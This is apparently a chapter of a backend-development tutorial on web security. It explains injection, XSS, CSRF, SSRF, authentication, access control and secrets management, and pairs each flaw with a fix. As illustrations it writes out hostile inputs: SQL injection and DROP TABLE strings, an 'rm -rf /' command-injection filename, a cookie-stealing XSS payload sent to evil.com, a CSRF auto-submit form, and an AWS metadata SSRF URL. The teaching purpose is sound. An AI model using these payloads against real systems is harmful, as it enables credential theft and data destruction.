# Part 19: Security

Systems aren't usually breached by mysterious geniuses — they're broken by a handful of well-known vulnerabilities: SQL injection, missing auth checks, guessable tokens, leaked secrets in Git history, default credentials.

We've already touched on auth in [Part 5](./part-05-auth.md), validation in [Part 6](./part-06-validation.md), and security headers in [Part 7](./part-07-middleware.md).

> **The goal is a mindset, not a checklist.** Libraries evolve, languages evolve, attackers evolve. This chapter makes you paranoid — so every time user input enters the system you instinctively ask the right questions.

---

## Think like an attacker

Attackers care about one question:

> **Where did the developer make an assumption?**

Every vulnerability below comes back to that. The developer assumed:

- The input from the user would be clean.
- The user was who they said they were.
- The request came from their own frontend.
- Nobody would open DevTools and tamper with parameters.
- Nobody would try the URL `/admin` directly.

Attackers don't use your app the way you designed it. They poke at every boundary, modify every input, and guess every assumption.

---

## Data crossing boundaries

**Almost every vulnerability is data crossing a boundary between contexts** — and being interpreted in the new context in a way the developer didn't expect.

Your backend speaks multiple languages at once:

- **SQL** — to the database.
- **HTML / CSS / JavaScript** — to the browser.
- **Shell / syscalls** — to the operating system.
- **HTTP / JSON** — to other services.

Each has its own grammar and special characters. When user input from one context is embedded into another, and the receiver can't tell data from code, you have an injection vulnerability.

> **Every time you hand user input to another system, ask three questions:**
> 1. Where is data crossing a boundary?
> 2. What am I assuming about this data?
> 3. What if my assumption is wrong?

---

## OWASP Top 10

OWASP maintains a [Top 10](https://owasp.org/Top10/) list of the most critical web application security risks. The 2021 edition:

1. Broken Access Control
2. Cryptographic Failures
3. Injection (SQL, NoSQL, OS, LDAP)
4. Insecure Design
5. Security Misconfiguration
6. Vulnerable and Outdated Components
7. Identification and Authentication Failures
8. Software and Data Integrity Failures
9. Security Logging and Monitoring Failures
10. Server-Side Request Forgery (SSRF)

The field's shared vocabulary. Read the full list.

---

## Injection

The clearest example of *data-crossing-a-boundary*: untrusted input is concatenated into a query/command that an engine interprets. The attacker engineers the input so the engine reads part of it as code.

### SQL injection

```python
# CATASTROPHIC
query = "SELECT * FROM users WHERE email = '" + email + "'"
cursor.execute(query)
```

**Happy path**: `alice@gmail.com` → normal query. **Attacker path**: email is `' OR '1'='1' --`:

```sql
SELECT * FROM users WHERE email = '' OR '1'='1' --'
```

- `'` closes the string the developer opened.
- `OR '1'='1'` adds an always-true condition.
- `--` comments out the trailing `'`.

The `WHERE` clause is true for every row — the attacker dumps the entire users table through a login form.

Appending `'; DROP TABLE users; --` deletes it entirely. Other payloads: `UNION SELECT` to extract data from other tables; database functions to read server files; in some configurations, OS command execution.

#### The fix: parameterized queries

**Parameterized queries** (prepared statements) send the SQL template and values as separate arguments. The database treats values as pure data — no character inside is ever parsed as SQL.

```python
# CORRECT
cursor.execute("SELECT * FROM users WHERE email = %s", (email,))
```

Or with an ORM:

```python
session.query(User).filter_by(email=email).all()
```

This applies to **every** query — `LIKE`, `ORDER BY`, `LIMIT`, anything user-influenced. Modern ORMs use parameterized queries by default; the only way to be vulnerable is to deliberately bypass them.

#### Second layer: database-user privileges

The DB user your app connects with should only have what it needs:

- **DML only** (`SELECT`, `INSERT`, `UPDATE`, `DELETE`) — not **DDL** (`DROP`, `ALTER`, `CREATE`).
- No `GRANT` rights.
- No access to tables it doesn't read from.

If concatenation ever slips back and an attacker attempts `DROP TABLE users`, the DB rejects it — the user doesn't have the privilege.

### Dynamic identifiers

Parameters work for *values*, not *table or column names*. For "sort by an arbitrary column," use an **allowlist**:

```python
SORTABLE = {"id", "name", "created_at"}
sort_col = request.args.get("sort", "id")
if sort_col not in SORTABLE:
    raise BadRequest("invalid sort column")
cursor.execute(f"SELECT * FROM users ORDER BY {sort_col}")
```

### NoSQL injection

Same problem in MongoDB. `{"password": {"$gt": ""}}` matches any password:

```python
# BAD
db.users.find_one({"name": request.json["name"], "password": request.json["password"]})
```

Fix: validate types (must be a string, not a dict) and use the driver's safe constructors.

### OS command injection

```python
# CATASTROPHIC
os.system(f"convert {filename} -resize 200x200 thumb.jpg")
```

`filename = "x.jpg; rm -rf /"` ends badly. Use the array form:

```python
subprocess.run(["convert", filename, "-resize", "200x200", "thumb.jpg"], check=True)
```

### LDAP, XPath, header, log, template injection...

The pattern repeats. **Never concatenate untrusted input into something that will be parsed.** Use the engine's parameterized API.

---

## Cross-Site Scripting (XSS)

Same root cause as SQL injection — **confusion between code and data** — but the boundary is now the browser. If an attacker gets JavaScript to execute inside another user's browser in your origin, that's XSS.

Once JS runs in your origin: read everything on the page, steal cookies/localStorage (unless `HttpOnly`), make authenticated API calls as the victim, redirect to phishing, rewrite the UI.

Classic trigger: user input reflected into HTML without escaping.

```python
# BAD
return f"<h1>Welcome, {name}!</h1>"
```

If `name = "<script>fetch('//evil.com?c='+document.cookie)</script>"`, every visitor runs it.

Three subtypes:

- **Reflected** — input echoed back immediately (search pages, error messages). Attacker sends a crafted URL.
- **Stored** — input saved and rendered later (comments, profiles, display names). Worst: affects every viewer.
- **DOM-based** — client JS reads input (from URL, `postMessage`) and writes it to the DOM unsafely — e.g. React's `dangerouslySetInnerHTML` (the name is a literal warning) fed with unsanitized markdown-to-HTML.

Defenses:

- **Output encoding at render time.** Modern templating engines (Jinja2, React JSX, Django, Go `html/template`) escape by default. Don't disable it. Don't build HTML by `+` or `f"…"`.
- **Sanitize HTML you must accept** (rich-text, markdown) — `bleach` (Python), DOMPurify (browser). Strip `<script>`, `on*` attributes, `javascript:` URLs.
- **`HttpOnly` cookies** so XSS can't read the session.
- **CSP** — [Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP). Tells the browser which script sources are trusted. **It's a last line of defense, not a fix** — if CSP is the only thing between you and RCE-in-the-browser, you've already lost. But it can turn a critical into a non-event when the first line slips.

---

## CSRF

A logged-in user visits an attacker page that submits a request to your site. The browser attaches the cookie automatically; your site executes "transfer $1000 to the attacker."

```html
<!-- on evil.com -->
<form action="https://yourbank.com/transfer" method="POST">
  <input name="amount" value="1000">
  <input name="to_account" value="attacker">
</form>
<script>document.forms[0].submit()</script>
```

Defenses (use multiple):

- **CSRF tokens.** Server embeds a random token in forms / a JS-readable cookie; validates on every state-changing request. Cross-origin attackers can't read it.
- **SameSite cookies.** `SameSite=Lax` (default-modern) or `Strict` — browsers don't send cookies on cross-site requests.
  - `Strict`: never sent cross-site, even on link clicks. Most secure, most disruptive.
  - `Lax`: sent on top-level navigations, not on cross-site form posts. Reasonable default.
  - `None` (with `Secure`): sent everywhere. Still needs CSRF tokens.
- **Custom headers** (e.g. `X-Requested-With`). Browsers don't send custom headers on simple cross-site requests; CORS preflight catches them.
- **Origin/Referer checks.** Reject state-changing requests where Origin doesn't match.

For pure JSON APIs consumed by SPAs that send tokens (not cookies), CSRF is largely irrelevant.

---

## SSRF

Your server fetches a URL from user input. The attacker points it at internal infrastructure.

```python
# BAD
def fetch_image(url):
    return requests.get(url).content
```

`url = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"` returns AWS instance credentials.

Defenses:

- **Allowlist** — only fetch from `cdn.example.com`, never arbitrary URLs.
- **Block private IPs and metadata endpoints** — `127.0.0.0/8`, `10.0.0.0/8`, `169.254.169.254`. Resolve once, then connect to the resolved IP (DNS rebinding defense).
- **Use IMDSv2** on AWS — requires a token; not accessible by accidental SSRF.
- **Run fetchers in network-isolated environments.**

SSRF used to be obscure; cloud metadata services made it suddenly very dangerous.

---

## Broken authentication

### Consider a managed auth provider

Before the pitfalls: in production, **seriously consider using an auth provider** (Clerk, Auth0, WorkOS, Supabase Auth, Keycloak) instead of rolling your own.

A "real" auth system includes:

- Email/password **plus** 3–5 social providers (Google, GitHub, Apple, Microsoft) with OAuth redirect flows.
- Identity linking so a user isn't duplicated when switching sign-in methods.
- Stateful sessions with device listings, per-session revocation, "log out everywhere."
- Password reset, email verification, MFA, passkeys.
- Rate limiting, account lockout, breach-password checks.
- Audit logs and compliance posture.

That's weeks to months of developer time, plus ongoing security maintenance. Pay until your bill makes migration worthwhile; at that point you'll have revenue and budget to do it properly.

Even with a provider, understand the concepts below — to configure it correctly and integrate it securely.

### Password storage: plain text → hash → salted hash → slow hash

**Plain text.** Store the password as typed. Disaster: when your DB leaks, ~70% of users' other accounts go with it.

**Hashed.** One-way hash: store the hash; compare at login. DB breach doesn't expose plaintext.

Problem: hashes are deterministic. Attackers precomputed **rainbow tables** mapping common passwords to their hashes. After a breach, any user with a common password is instantly cracked.

**Salted hash.** Generate a random per-user **salt** (16+ bytes), store alongside the hash, and hash `password || salt`. Two users with the same password have different hashes; rainbow tables are useless.

**Slow hash.** Modern GPUs compute billions of SHA-256 hashes per second. Even with salts, common passwords are brute-forced in hours. Use hash functions that are deliberately slow: **bcrypt**, **scrypt**, or today's recommended default, **Argon2id**.

A 400ms hash is imperceptible to a user logging in once, but drops an attacker from a billion guesses/second to two or three. Tune the cost factor to ~100–500ms on production hardware; raise it every few years as hardware improves.

(See [Part 5](./part-05-auth.md) for language-specific examples.)

### Other common pitfalls

- **Weak password policies.** Use [zxcvbn](https://github.com/dropbox/zxcvbn) for strength checks and [Have I Been Pwned](https://haveibeenpwned.com) to reject known-breached passwords.
- **Tokens with no expiry.** A leaked token is forever. Short lifespans + refresh tokens.
- **Predictable session IDs.** Cryptographically random, ≥128 bits. 128 bits is more values than atoms in the observable universe — guessing is effectively impossible.
- **Insecure password reset flows.** Guessable tokens, no expiry, no rate-limiting. Make them single-use, time-boxed, high-entropy.
- **Account enumeration.** "Email not found" vs "Wrong password" reveals which emails are registered. Return the same generic error for both.
- **Session fixation.** Issuing a session ID before login that survives login. Always rotate on login.
- **Missing MFA on sensitive accounts** — admins, finance, password resets.

### Sessions: what the server does on login

1. **Generate a cryptographically random session ID** (128–256 bits, CSPRNG — `secrets` in Python, `crypto/rand` in Go).
2. **Store the session server-side** (Postgres, Redis) with metadata: user ID, IP, user-agent, issued-at, expires-at. Revocation = delete the row.
3. **Send the session ID in a `Set-Cookie`** with `HttpOnly; Secure; SameSite=Lax` (see [Securing cookies](#securing-cookies) below).

On each request, the browser sends the cookie back. The server looks up the ID, finds the associated user, and the request proceeds.

### Stateful vs stateless: an opinionated take

- **Stateful (server-side sessions).** Server stores the session; client holds only an opaque ID.
- **Stateless (JWT).** Server signs a token containing claims; nothing stored server-side.

JWTs feel attractive for horizontal scaling, but come with real operational pain:

- **Revocation is hard.** You can't "delete" a JWT. If an account is compromised, you can't log out everywhere until the token expires.
  - *Blacklist*: keep server-side revoked tokens — congratulations, you have state again.
  - *Short access tokens + refresh tokens*: 5–15 min access token + longer-lived refresh token. But the refresh token must be server-tracked to be revocable — again, state.
- **The payload is just base64, not encrypted.** Don't put sensitive data in JWTs.
- **Storage dilemma.** `localStorage` is readable by any JS (XSS steals it). `HttpOnly` cookies — at that point you're back to a cookie-based session, minus the revocation story.

**Recommendation:** prefer stateful sessions unless you have a concrete horizontal-scaling reason — and even then, a shared Redis covers it. Use JWTs for service-to-service tokens and short-lived authz tokens from an identity provider, not by default.

If you do use JWTs: short access-token lifetimes, refresh-token rotation backed by server state, `HttpOnly` cookies — not `localStorage`.

---

## Insecure deserialization

Some formats (pickle, Java serialization, PHP `unserialize`) construct objects of arbitrary classes — including ones with side effects in constructors. Attacker-controlled bytes can execute code.

```python
# CATASTROPHIC
import pickle
data = pickle.loads(request.body)  # attacker-controlled bytes → RCE
```

Defenses:

- **Use safe formats**: JSON, MessagePack, Protobuf. They describe data, not code.
- **For richer formats, use safe loaders**: `yaml.safe_load`, never `yaml.load(...)`; signed payloads via HMAC; whitelisted classes in Java.
- **Schema-validate** deserialized data ([Part 6](./part-06-validation.md)).

---

## Broken access control

**Authentication** asks "who is this?". **Authorization** asks "what can they do?". Most authorization bugs come from: **checking permissions at the routing layer and trusting every layer below**.

A typical request flow:

```
request → routing (auth middleware) → handler → service → repository → DB
```

Middleware runs `require_auth` and `require_permission("read:invoice")`. The user passes. But:

```python
# Handler
@app.get("/invoices")
def list_invoices(id: int):
    return invoice_repo.find_by_id(id)

# Repository
def find_by_id(id):
    return db.execute("SELECT * FROM invoices WHERE id = %s", (id,))
```

The user is allowed to read invoices *in general* — but which invoices? Passing `?id=42` returns invoice 42 regardless of who owns it. The attacker changes the URL and reads everyone's.

> **Authorization must be enforced at the point of data access, not just at the edge of the system.**

Fix: push ownership into the query:

```python
def find_by_id(id, user_id):
    return db.execute(
        "SELECT * FROM invoices WHERE id = %s AND user_id = %s",
        (id, user_id),
    )
```

Plumb `user_id` from request context (never from a client-controlled parameter). Do this for `SELECT`, `UPDATE`, and `DELETE`.

### Two shapes of authorization attack

- **Horizontal (BOLA / IDOR)** — user stays at their privilege level but widens into other users' data. Alice reads Bob's invoice. Prevented by ownership filters at the repository layer.
- **Vertical (BFLA)** — user escalates into higher-privilege functions. A member hits `/admin/invoices` and succeeds. Often paired with **mass assignment** (`is_admin: true` in a user-update payload). Prevented by role checks at the routing layer:

```python
@app.get("/admin/invoices")
@require_role("admin")
@require_auth
def list_all_invoices():
    return invoice_repo.find_all()
```

"Security through obscurity" — assuming nobody will guess the admin URL — is not a defense.

### 403 vs 404: don't confirm existence

```python
# LEAKS
order = db.get_order(order_id)
if order is None:
    raise NotFound()
if order.user_id != user.id:
    raise Forbidden()     # "this exists, but not yours" — enumeration leak
```

Returning 403 confirms the row exists. An attacker scripts `for id in range(100_000): GET /orders/<id>` and enumerates every valid ID.

Use the ownership-filtered query instead — the handler can't tell the difference between "doesn't exist" and "not yours":

```python
# SAFE
order = db.execute(
    "SELECT * FROM orders WHERE id = %s AND user_id = %s",
    (order_id, user.id),
)
if order is None:
    raise NotFound()      # covers both cases
return order
```

### Predictable IDs enable enumeration

Auto-increment integer IDs make enumeration trivial. Use UUIDs (or similarly unguessable identifiers) for resources whose existence or count you don't want to leak. Not a substitute for ownership checks — just removes the "I can guess valid IDs" primitive.

### Mass-assignment

```python
# BAD
user = User(**request.json)          # attacker sends {"is_admin": true}

# GOOD
user_data = UserCreateSchema().load(request.json)  # only declared fields pass
user = User(**user_data)
```

Validate at the boundary; reject unknown fields; never hydrate models directly from request bodies.

### A 4-point mitigation framework

1. **Centralize authorization logic.** A single `authz.can(user, "read", order)` every endpoint calls — not ad-hoc `if user.id == order.user_id` sprinkled through handlers. Easy to audit, easy to change policy.
2. **Default deny.** If policy doesn't explicitly grant access, deny it. New endpoints fail closed until someone writes a rule.
3. **Test authorization specifically.** Not just "Alice can see her orders" — also "Alice cannot see Bob's orders," "a member cannot hit `/admin`," "unauthenticated request is rejected." Automated in CI.
4. **Audit logs.** Every sensitive-resource access (admin endpoints, PII reads, exports) logs who, what, when. Every failed authz check logs as a security event.

---

## Secure design principles

### Least privilege

Every component (user, service, process, key) gets the minimum access needed. When something is compromised, the blast radius is small.

### Defense in depth

Layer controls. WAF catches injection — great. Prepared statements catch it — also great. DB user can't write system tables — even better. Each layer is fallible; together they're hard to defeat.

### Fail-secure

When something goes wrong, deny. Auth service is down? Deny. Permission check errored? Deny. Don't open up "to keep things working."

### Separation of duties

The person who deploys shouldn't approve. The system that holds keys shouldn't be the one that uses them. CI/CD credentials shouldn't be readable from prod.

### Security by default

Make the secure path the easy path:

```python
def render_template(template, **vars):
    return jinja2.Environment(autoescape=True).from_string(template).render(**vars)
```

### Don't roll your own crypto

Use vetted libraries (`cryptography`, `crypto/*`, `tink`), vetted protocols (TLS, JWT with RS256, libsodium), and vetted patterns (HMAC for signing, AEAD for encryption). If you're implementing a stream cipher, stop.

---

## Input validation

Detail in [Part 6](./part-06-validation.md). For security:

- **Validate at the boundary.** Schema validation on every body, query, header.
- **Reject unknown fields** — avoids mass assignment.
- **Allowlists, not denylists.** "Only A–Z, 0–9, `-`" beats "no semicolons." Attackers find inputs you didn't think of.
- **Normalize before checking.** Unicode normalization, lowercase emails, trim. Otherwise `Admin`, `admin`, and `Aᴅᴍɪɴ` all bypass your "no admin" rule.

Sanitization is for content you must accept (rich text, file uploads): `bleach`, DOMPurify. Never roll your own.

---

## Rate limiting

Without rate limits, attackers brute-force passwords, stuff credentials, enumerate IDs, scrape data, or DoS you. Stack three layers.

### Layer 1: per-IP

```python
@rate_limit(per="ip", limit="10/minute", endpoint="/login")
def login(): ...
```

Blocks naive automated attacks. Limitations:

- Shared outgoing IPs (corporate NAT, mobile carriers) — tune generously or you'll lock out real users.
- Attackers rotate IPs — botnets, residential proxies. Per-IP doesn't touch determined attackers.

### Layer 2: per-account

```python
# 5 failures in 15 minutes → 1-hour lockout.
```

Catches targeted brute-force even when source IPs rotate. Watch for:

- **DoS-by-deliberate-lockout.** Attacker floods failed logins for your CEO. Consider alerting via email instead of hard-locking, or lock briefly and escalate with CAPTCHA.
- **Credential stuffing.** The attacker tries each leaked `email:password` pair exactly once — per-account limits don't catch it because there's no repeat hit on the same account.

### Layer 3: global

```python
# System-wide cap: e.g. 1000 failed logins/min across all accounts.
# Past threshold → alert + CAPTCHA + temporary IP blocklists.
```

Doesn't protect individual accounts, but tells you an attack is happening — a sharp spike above the global baseline signals incident response.

### Combine with

- **CAPTCHA** once patterns look suspicious (hCaptcha, Cloudflare Turnstile).
- **Breached-password checks** (Have I Been Pwned k-Anonymity API) at sign-up and reset.
- **Audit logging** of failures — fuel for anomaly detection.

Implementation mechanics in [Part 7](./part-07-middleware.md). Operational discussion in [Part 17](./part-17-observability.md).

---

## Securing cookies

```
Set-Cookie: session=xyz123; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=3600
```

- **`HttpOnly`** — JS can't read it. XSS can't steal the session.
- **`Secure`** — only over HTTPS.
- **`SameSite=Lax`** (or `Strict`) — CSRF protection.
- **`Path=/`** — limit scope.
- **`Max-Age`** — short lifetime.
- **Scope to a subdomain** (`.api.example.com`) where possible.

Don't store sensitive data *in* the cookie value — only an opaque session ID. At rest it's plain text on the user's disk.

---

## MITM and TLS

Without TLS, anyone on the network path can read and modify traffic. Always use HTTPS. Plus:

- **HSTS** (`Strict-Transport-Security: max-age=31536000; includeSubDomains; preload`) — browsers refuse HTTP for the next year. Submit to the [HSTS preload list](https://hstspreload.org/).
- **Strong TLS config**: TLS 1.2+ (preferably 1.3), modern ciphers, no SSLv3/1.0/1.1. Use [Mozilla's SSL config generator](https://ssl-config.mozilla.org/).
- **Valid certificates**, auto-renewed (Let's Encrypt + Certbot, or cloud managed certs).
- **Internal traffic too.** mTLS for service-to-service is the gold standard.

---

## Vulnerable dependencies

Equifax (2017): unpatched Apache Struts. Log4shell (2021): Log4j everywhere.

- **Dependency scanning** in CI: `pip-audit`, `npm audit`, `cargo audit`, Dependabot, Snyk, Trivy.
- **Pin** for reproducibility, **update regularly** for patches. Weekly automated PRs beat yearly mass migrations.
- **Minimize dependencies.** Each `npm install` brings hundreds of transitive packages.
- **Subscribe** to security advisories for major frameworks.

---

## Logging security events

Log: login attempts (success/failure), password resets, permission denials, admin actions, sensitive resource access (PII reads, exports), rate-limit triggers, account lockouts.

Alert on: spiking login failures, password reset followed by login from a new geography, privilege escalation, unusual mass query patterns.

Keep these in a separate, more restricted stream than general application logs. Compliance often requires it. ([Part 17](./part-17-observability.md).)

---

## Secrets management

**Don't:**

- Commit secrets to Git (use `.gitignore`, scan with gitleaks).
- Log secrets.
- Pass secrets in URLs (they end up in proxy logs and browser history).
- Hard-code secrets in containers or config files.

**Do:**

- Use a secrets manager (AWS Secrets Manager, HashiCorp Vault, Doppler).
- Rotate on a schedule and after personnel changes.
- Use short-lived credentials where possible (IAM roles, OIDC federation).
- Audit secret access.

Detail in [Part 16](./part-16-configuration.md).

---

## A practical checklist

For any new endpoint:

- [ ] Input validated (type, format, length, allowlist).
- [ ] User authenticated.
- [ ] User authorized for this specific resource.
- [ ] Queries parameterized.
- [ ] Rate-limited.
- [ ] Errors don't leak details.
- [ ] Sensitive fields excluded from logs.
- [ ] Security headers set.
- [ ] Tests cover unauthorized-access cases.

For the system:

- [ ] HTTPS everywhere with HSTS.
- [ ] CSP set and tuned.
- [ ] Cookies HttpOnly, Secure, SameSite.
- [ ] Passwords with bcrypt/scrypt/Argon2.
- [ ] Sessions/tokens short-lived; rotated on login.
- [ ] Dependencies scanned in CI; patches applied weekly.
- [ ] Secrets in a manager, never in code.
- [ ] Security events logged and monitored.
- [ ] Backups exist, tested, restorable.
- [ ] Incident response plan exists.

---

## Common mistakes

- **Trusting client-side validation.** Validate again on the server.
- **Authorization in the UI but not the API.** Hidden buttons don't stop attackers.
- **403 vs 404 confusion.** 403 confirms a resource exists. Default to 404 when unauthorized.
- **No security tests.** Add "Alice cannot read Bob's order" tests.
- **Catch-all logging including request bodies.** Bodies contain passwords, tokens, PII.
- **Allowing arbitrary URLs in user input.** Webhook destinations, image fetchers — allowlist.
- **Long-lived API tokens with no scope.** Scope, expire, rotate.
- **Treating internal services as trusted.** "It's behind the firewall" — until someone gets a foothold. Authenticate service-to-service.
- **Database open to the internet.** Bind to private networks.
- **No incident response plan.** Unprepared turns a contained incident into a public catastrophe. Practice tabletops.

---

## The security mindset

Every vulnerability — SQL injection, XSS, CSRF, SSRF, BOLA, mass assignment, command injection, deserialization — is the same shape:

**Data crosses a boundary between trust zones and is reinterpreted in a way the developer didn't expect.**

- SQL injection: user text → SQL parser.
- XSS: user text → HTML/JS parser.
- Command injection: user text → shell interpreter.
- SSRF: user-controlled URL → server's network trust zone.
- BOLA: user-supplied ID → query that should have had `WHERE user_id = ...`.

Ask three questions reflexively — during design, code review, and while writing code:

1. **Where is data crossing a boundary?**
2. **What am I assuming about this data?**
3. **What if my assumption is wrong?**

### Defense in depth, concretely

No single layer is perfect. Design so an attacker has to defeat multiple independent layers.

1. **Input validation at the boundary.** Schema, types, lengths, allowlists.
2. **Parameterized operations.** Separate structure from data — parameterized queries, argument arrays for subprocess, auto-escaping templates. Never concatenate user input into code.
3. **Authorization at the point of access.** Ownership in the query, not two layers upstream.
4. **Security headers and policies.** CORS, CSP, HSTS, `HttpOnly`/`Secure`/`SameSite` — limits blast radius when something slips.
5. **Monitoring and audit logs.** Log sensitive access, failed authz, anomalous patterns. Alert on what matters.

### Going deeper

- **[PortSwigger Web Security Academy](https://portswigger.net/web-security)** — lab-based curriculum covering SQL injection, XSS, CSRF, SSRF, OS command injection, authentication bugs, OAuth/JWT attacks, clickjacking, race conditions, and more. The single best free resource on web security.
- **[OWASP Top 10](https://owasp.org/Top10/)** and the **[OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/)** — the Cheat Sheets go deep on Authentication, Session Management, Password Storage, REST Security, and more.

> Security is not a checklist you complete. It's a mindset you cultivate — the reflex to ask, every time user input hits another system, "where did I make an assumption?"

---

## Exercises

1. **OWASP walk-through** — pick one endpoint, walk through all 10 OWASP categories, check for each vulnerability. For each, either explain the protection or write a test that exposes it (then fix it).

2. **Diagnose a privilege escalation** — a user reports `?role=admin` gives admin access. What's the likely bug, what category, what's the architectural fix, and what automated test prevents regression?

3. **Audit for leaked secrets** — run `gitleaks` or `trufflehog` on a repo. Find one (or fabricate one). Walk through: rotate, scrub from history (or accept it's public), update the codebase, prevent recurrence.

4. **Write authorization tests** — for an endpoint returning a resource by ID, write three tests: "owner can read," "non-owner gets 404 (not 403)," "unauthenticated gets 401." Run in CI.

When ready, continue to [Part 20: Scaling and Performance](./part-20-scaling.md).
